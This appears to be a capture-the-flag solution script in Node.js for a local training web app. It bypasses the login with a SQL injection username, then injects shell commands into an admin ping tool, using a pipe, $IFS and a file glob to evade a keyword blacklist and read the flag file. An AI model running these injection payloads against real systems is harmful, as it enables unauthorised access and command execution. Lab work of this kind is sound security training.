#!/usr/bin/env node
// Challenge 3 - Server Check: command injection in the admin ping tool.
// Needs an admin session first (challenge 1). The server must run on Linux (Docker image).
// Usage: node solutions/03-server-check.js [base_url]
const BASE = process.argv[2] || 'http://localhost:3000';

const unescape = (s) => s.replace(/&#34;/g, '"').replace(/&#39;/g, "'").replace(/&lt;/g, '<').replace(/&gt;/g, '>').replace(/&amp;/g, '&');

(async () => {
  // 1. Become admin with the challenge 1 injection.
  const login = await fetch(`${BASE}/login`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
    body: new URLSearchParams({ username: "admin' --", password: 'x' }),
    redirect: 'manual',
  });
  const cookie = login.headers.get('set-cookie').split(';')[0];

  const run = async (host) => {
    const html = await (await fetch(`${BASE}/admin/tools/ping`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/x-www-form-urlencoded', Cookie: cookie },
      body: new URLSearchParams({ host }),
    })).text();
    const out = html.match(/<pre class="output">([\s\S]*?)<\/pre>/);
    const err = html.match(/<div class="flash error">([^<]*)</);
    return out ? unescape(out[1]) : `(blocked) ${err ? unescape(err[1]) : ''}`;
  };

  // 2. The blacklist blocks ";", "&", spaces, "cat" and "flag"... but not "|" or $IFS.
  console.error(`> 127.0.0.1;id          -> ${(await run('127.0.0.1;id')).trim()}`);
  console.error(`> 127.0.0.1|id          -> ${(await run('127.0.0.1|id')).trim()}`);
  console.error(`> 127.0.0.1|ls$IFS/tmp  ->\n${(await run('127.0.0.1|ls$IFS/tmp')).trim()}`);

  // 3. Read the flag file without typing "cat" or "flag": head + a glob.
  const out = await run('127.0.0.1|head$IFS/tmp/fl*');
  const flag = out.match(/CMCTF\{[^}]+\}/);
  if (!flag) throw new Error(`flag not found, output was: ${out}`);
  console.log(flag[0]);
})().catch((e) => { console.error(e.message); process.exit(1); });
